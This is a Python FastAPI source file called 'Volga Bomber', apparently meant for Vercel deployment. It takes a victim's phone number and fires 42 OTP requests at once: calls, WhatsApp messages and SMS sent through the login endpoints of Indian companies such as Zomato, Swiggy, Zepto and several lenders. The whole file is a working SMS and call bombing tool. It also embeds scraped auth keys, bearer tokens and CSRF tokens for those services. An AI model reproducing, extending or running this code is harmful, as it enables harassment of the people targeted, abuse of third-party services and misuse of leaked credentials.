# language: Python, file: main.py, runtime: Python 3.11
# Volga Bomber — 42 endpoints (4 call + 6 WA + 32 SMS), Vercel FastAPI
import asyncio
import httpx
from fastapi import FastAPI, Request
from fastapi.responses import HTMLResponse, JSONResponse

app = FastAPI()

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36",
    "Accept": "application/json, text/plain, */*",
}

APIS = [
    # ===== CALL (4) =====
    {"name":"Zomato_Call","method":"POST","url":"https://www.zomato.com/php/asyncLogin.php","headers":{"Content-Type":"application/x-www-form-urlencoded"},"data":"phone={phone}"},
    {"name":"Swiggy_Call","method":"POST","url":"https://profile.swiggy.com/api/v3/app/request_call_verification","headers":{"Content-Type":"application/json"},"json":{"mobile":"{phone}"}},
    {"name":"MagicPin_Call","method":"POST","url":"https://webapi.magicpin.in/ultron-web/sentAuthOtp_v2/","headers":{"Content-Type":"application/json","auth-secret-key":"kQLMCQBrfevxhzuPpFWT","origin":"https://magicpin.in","referer":"https://magicpin.in/"},"json":{"phoneNumber":"91{phone}","authMethod":"call","token":""}},
    {"name":"Refyne_Call","method":"POST","url":"https://prod-api.refyne.co.in/auth/v3/send-otp","headers":{"Content-Type":"application/json"},"json":{"channel":"IVR","recipient":"{phone}"}},
    # ===== WHATSAPP (6) =====
    {"name":"MuscleBlaze_WA","method":"GET","url":"https://www.muscleblaze.com/veronica/user/validate/whatsapp/9/{phone}/signup?plt=2&st=9","headers":{"HKAUTH":"396144437|9l7fQT5m5HJtTrXqRZiWdQ==","pageuri":"/","st":"9","plt":"2"}},
    {"name":"KPN_WhatsApp","method":"POST","url":"https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB","headers":{"Content-Type":"application/json"},"json":{"phone_number":{"number":"{phone}","country_code":"+91"}}},
    {"name":"HERE_WA","method":"POST","url":"https://app-api.here.co.in/users/v1/customer-portal/send-otp-for-portal","headers":{"Content-Type":"application/json"},"json":{"mobile":"{phone}","countryCodeId":"b43569eb-6798-43fb-8d27-47d55d7c544b","source":"whatsapp"}},
    {"name":"VisitApp_WA","method":"POST","url":"https://api.getvisitapp.com/v3/new-auth/login-phone","headers":{"Content-Type":"application/json"},"json":{"channel":"whatsapp","resend":True,"countryCode":91,"phone":"{phone}","platform":"WEB"}},
    {"name":"Havells_WA","method":"POST","url":"https://havells.com/otplogin/account/otploginpost/","headers":{"Content-Type":"application/x-www-form-urlencoded"},"data":"form_key=GvFYqgGVWCkuLoNT&mobile_number={phone}&is_whatsapp_promo=on"},
    {"name":"Refyne_WA","method":"POST","url":"https://prod-api.refyne.co.in/auth/v3/send-otp","headers":{"Content-Type":"application/json"},"json":{"channel":"WHATSAPP","recipient":"{phone}"}},
    # ===== SMS (32) =====
    {"name":"NoBroker","method":"POST","url":"https://www.nobroker.in/api/v3/account/otp/send","headers":{"Content-Type":"application/x-www-form-urlencoded"},"data":"phone={phone}&countryCode=IN"},
    {"name":"Housing","method":"POST","url":"https://login.housing.com/api/v2/send-otp","headers":{"Content-Type":"application/json"},"json":{"phone":"{phone}","country_url_name":"in"}},
    {"name":"Swiggy_SMS","method":"POST","url":"https://www.swiggy.com/mapi/auth/sms-otp","headers":{"Content-Type":"application/json","origin":"https://www.swiggy.com","referer":"https://www.swiggy.com/auth"},"json":{"mobile":"{phone}","_csrf":"wYqwp6Boyjtu-la46bXHvrfnJrrsKmi4MmM3RTGk"}},
    {"name":"Revv","method":"POST","url":"https://st-core-admin.revv.co.in/stCore/api/customer/v1/init","headers":{"Content-Type":"application/json"},"json":{"mobile":"{phone}","deviceType":"website"}},
    {"name":"GoKwik","method":"POST","url":"https://gkx.gokwik.co/v3/gkstrict/auth/otp/send","headers":{"Content-Type":"application/json","origin":"https://gokwik.co","referer":"https://gokwik.co/"},"json":{"phone":"{phone}","country":"in"}},
    {"name":"RupeeLending","method":"POST","url":"https://rupeelending.com/apply-now/send-otp","headers":{"Content-Type":"application/json","origin":"https://rupeelending.com","referer":"https://rupeelending.com/apply-now"},"json":{"mobile":"{phone}"}},
    {"name":"Univest","method":"GET","url":"https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={phone}","headers":{"origin":"https://univest.in","referer":"https://univest.in/"}},
    {"name":"Zepto","method":"POST","url":"https://bff-gateway.zepto.com/api/v1/user/customer/send-otp-sms/","headers":{"Content-Type":"application/json","origin":"https://www.zepto.com","referer":"https://www.zepto.com/","X-Requested-With":"via.bolte"},"json":{"mobileNumber":"{phone}"}},
    {"name":"MuscleBlaze","method":"GET","url":"https://www.muscleblaze.com/veronica/user/validate/9/{phone}/signup?plt=2&st=9","headers":{"origin":"https://www.muscleblaze.com","referer":"https://www.muscleblaze.com/","HKAUTH":"396144437|9l7fQT5m5HJtTrXqRZiWdQ==","pageuri":"/","st":"9","plt":"2"}},
    {"name":"MuthootFinance","method":"POST","url":"https://www.muthootfinance.com/smsapi.php","headers":{"Content-Type":"application/x-www-form-urlencoded","origin":"https://www.muthootfinance.com","referer":"https://www.muthootfinance.com/services/Insta-OD/"},"data":"mobile={phone}&pin=Xmd6TERfO1haXjo3"},
    {"name":"TataCapital_HL","method":"POST","url":"https://hlonline.tatacapital.com/APILayer/dlp/otp/services/generateOtp","headers":{"Content-Type":"application/json","origin":"https://www.tatacapital.com","referer":"https://www.tatacapital.com/"},"json":{"mobileNumber":"{phone}","isNew":1,"deviceOs":"web","sourceName":"Website","webOsCapture":"Linux aarch64","deviceCapture":"Web-Android"}},
    {"name":"Apna","method":"POST","url":"https://production.apna.co/api/userprofile/v1/otp/","headers":{"Content-Type":"application/json","origin":"https://apna.co","referer":"https://apna.co/"},"json":{"hash_type":"original","phone_number":"91{phone}","retries":0}},
    {"name":"Factori","method":"POST","url":"https://factori.com/login/check_user_exists","headers":{"Content-Type":"application/x-www-form-urlencoded","origin":"https://factori.com","referer":"https://factori.com/my-account"},"data":"mobNumber={phone}&countryCode=91"},
    {"name":"Allen","method":"POST","url":"https://api.allen-live.in/api/v1/auth/sendOtp?center_id=&source=home-page-login","headers":{"Content-Type":"application/json","x-device-id":"9aad014a-4181-4fe7-99e1-9ac721e538b4","x-client-type":"mweb","origin":"https://allen.in","referer":"https://allen.in/"},"json":{"country_code":"91","phone_number":"{phone}","persona_type":"STUDENT","otp_type":"SHARED_DEFAULT"}},
    {"name":"Rupyalelo","method":"POST","url":"https://apply.rupyalelo.com/api/login","headers":{"Content-Type":"application/json","origin":"https://apply.rupyalelo.com","referer":"https://apply.rupyalelo.com/auth"},"json":{"mobile":"{phone}"}},
    {"name":"ClickMyLoan","method":"POST","url":"https://appb.clickmyloan.com/api/v2/authentication/phone_no_verify/","headers":{"Content-Type":"application/json","origin":"https://web.clickmyloan.com","referer":"https://web.clickmyloan.com/"},"json":{"phone_number":"{phone}"}},
    {"name":"CreditSea","method":"POST","url":"https://backend.creditsea.com/api/v1/otp/generate-otp","headers":{"Content-Type":"application/json","platform":"CREDITSEA","origin":"https://www.creditsea.com","referer":"https://www.creditsea.com/"},"json":{"phoneNumber":"{phone}","isWebUser":True}},
    {"name":"NexiLoans","method":"POST","url":"https://api-backend.nexiloans.com/user/otp/send","headers":{"Content-Type":"application/json","origin":"https://apply.nexiloans.com","referer":"https://apply.nexiloans.com/"},"json":{"mobile":"{phone}"}},
    {"name":"Creditt","method":"POST","url":"https://prod-v4-app-api.credittapi.com/app/auth/mobile/otp/sent","headers":{"Content-Type":"application/json","appStore":"web_app","api_version":"1.0","appVersion":"1.0.21","platform":"3","origin":"https://loan.credittnow.com","referer":"https://loan.credittnow.com/"},"json":{"mobile":"{phone}"}},
    {"name":"UdhaarPortal","method":"POST","url":"https://crm.udhaarportal.com/api/Api/Website/InstantJourneyController/appCustomerRegisteration","headers":{"Content-Type":"application/json; charset=UTF-8","Auth":"ZTI4MTU1MzE4NWQ2MGQyZTFhNWM0NGU3M2UzMmM3MDM=","origin":"https://www.udhaarportal.com","referer":"https://www.udhaarportal.com/"},"json":{"mobile":"{phone}","event_name":"login","utm_source":"","utm_medium":"","utm_campaign":"","utm_term":"","utm_content":""}},
    {"name":"BlinkrLoan","method":"POST","url":"https://backend.blinkrloan.com/api/user/v3/send-otp","headers":{"Content-Type":"application/json","origin":"https://www.blinkrloan.com","referer":"https://www.blinkrloan.com/"},"json":{"PAN":"ABCDE1234F","phone_number":"{phone}","lat":"26.123456","lng":"77.123456","url":"https://www.blinkrloan.com/apply/pan-mobile"}},
    {"name":"SabkaLoan","method":"POST","url":"https://api.sabkaloan.com/api/send-otp","headers":{"Content-Type":"application/json","origin":"https://sabkaloan.com","referer":"https://sabkaloan.com/"},"json":{"mobile":"{phone}"}},
    {"name":"InCred","method":"POST","url":"https://gateway-api.incred.com/website-bff/public/v1/common/login/otpgenerate","headers":{"Content-Type":"application/json","origin":"https://www.incred.com","referer":"https://www.incred.com/"},"json":{"MOBILE":"{phone}","UTM_DETAILS":{"partnerId":"9250608873861026P"},"ON_BOARDING_TYPE":"FROM_LOAN_ENQUIRY","STATUS":"Pending"}},
    {"name":"Sephora","method":"POST","url":"https://sephora.in/api/service/application/user/authentication/v1.0/login/otp?platform=6523fa5f41f4eb4c10a1d869","headers":{"Content-Type":"application/json","authorization":"Bearer NjUyM2ZhNWY0MWY0ZWI0YzEwYTFkODY5Ong5Z0hpYWVpZA==","origin":"https://sephora.in","referer":"https://sephora.in/"},"json":{"mobile":"{phone}","country_code":"91"}},
    {"name":"MagicPin_SMS","method":"POST","url":"https://webapi.magicpin.in/ultron-web/sentAuthOtp_v2/","headers":{"Content-Type":"application/json","auth-secret-key":"kQLMCQBrfevxhzuPpFWT","origin":"https://magicpin.in","referer":"https://magicpin.in/"},"json":{"phoneNumber":"91{phone}","authMethod":"sms","token":""}},
    {"name":"Oziva_SMS","method":"POST","url":"https://api.prod.oziva.in/nitro/send/","headers":{"Content-Type":"application/json"},"json":{"phone":"{phone}","source":"order_management","type":"sms","consentForAddressUse":False}},
    {"name":"Codfirm_SMS","method":"POST","url":"https://api.codfirm.in/api/customers/login/otp/send","headers":{"Content-Type":"application/json","x-csrf-token":"bXk9WldL-j4gsD033RFgKkp1R7vsCBqaf6XI"},"json":{"medium":"sms","storeUrl":"clinikally.myshopify.com","phone":"{phone}"}},
    {"name":"VisitApp_SMS","method":"POST","url":"https://api.getvisitapp.com/v3/new-auth/login-phone","headers":{"Content-Type":"application/json"},"json":{"phone":"{phone}","countryCode":91,"platform":"WEB","ssoInfo":None,"storedUTMParams":{},"emailCode":"","evId":""}},
    {"name":"RamFincorp","method":"POST","url":"https://loan-api.ramfincorp.com/customers/customer-login-byMobile?utm_source=Spectrum_1203M_","headers":{"Content-Type":"application/json","origin":"https://loan.ramfincorp.com","referer":"https://loan.ramfincorp.com/"},"json":{"mobile":"{phone}"}},
    {"name":"SmartCoin_SMS","method":"POST","url":"https://webapp.smartcoin.co.in/webflow/pre_auth/otp/request","headers":{"Content-Type":"application/json","user_platform":"WEBFLOW","platform_code":"olyv","origin":"https://app.olyv.co.in"},"json":{"phone_number":"{phone}","app_version":"100101","channel":"SMS","request_type":"REGISTRATION","onboarding_consent":True}},
    {"name":"IGP_SMS","method":"POST","url":"https://www.igp.com/v2/loginSignup","headers":{"Content-Type":"application/json; charset=UTF-8"},"json":{"email":"","mprefix":"91","mob":"{phone}","cid":"99","claimNumber":False,"newUserFlag":False,"verifyOtp":False,"otp":"","isGuest":False,"isInternational":False}},
    {"name":"Licious","method":"POST","url":"https://www.licious.com/auth/api/v1/sendOtp","headers":{"Content-Type":"application/json","origin":"https://www.licious.com","referer":"https://www.licious.com/"},"json":{"mobile":"{phone}","countryCode":"+91"}},
    {"name":"Happi_SMS","method":"POST","url":"https://dev-services.happimobiles.com/api/user-login/homepage","headers":{"Content-Type":"application/json"},"json":{"mobile":"{phone}"}},
]


def fill(tpl, phone):
    if isinstance(tpl, str): return tpl.replace("{phone}", phone)
    if isinstance(tpl, dict): return {k: fill(v, phone) for k, v in tpl.items()}
    if isinstance(tpl, list): return [fill(v, phone) for v in tpl]
    return tpl


async def hit(client, api, phone):
    try:
        url = api["url"].replace("{phone}", phone)
        headers = {**HEADERS, **fill(api.get("headers", {}), phone)}
        kw = {"headers": headers, "timeout": 6.0, "follow_redirects": True}
        if "json" in api: kw["json"] = fill(api["json"], phone)
        elif "data" in api: kw["content"] = fill(api["data"], phone).encode()
        r = await client.request(api["method"], url, **kw)
        return 200 <= r.status_code < 400
    except Exception:
        return False


@app.post("/api/bomb")
async def bomb(req: Request):
    body = await req.json()
    phone = "".join(c for c in str(body.get("phone", "")) if c.isdigit())
    if phone.startswith("91") and len(phone) > 10:
        phone = phone[-10:]
    if len(phone) != 10:
        return JSONResponse({"error": "10-digit number required"}, status_code=400)

    ordered = sorted(
        APIS,
        key=lambda a: 0 if "_Call" in a["name"] else (1 if "_WA" in a["name"] or "WhatsApp" in a["name"] else 2)
    )

    async with httpx.AsyncClient(http2=False, verify=False) as client:
        sem = asyncio.Semaphore(15)
        async def guarded(api):
            async with sem:
                return await hit(client, api, phone)
        results = await asyncio.gather(*[guarded(api) for api in ordered])
    return {"ok": sum(1 for r in results if r), "total": len(ordered)}


@app.get("/", response_class=HTMLResponse)
async def index():
    with open("index.html", "r", encoding="utf-8") as f:
        return f.read()


if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=8000)
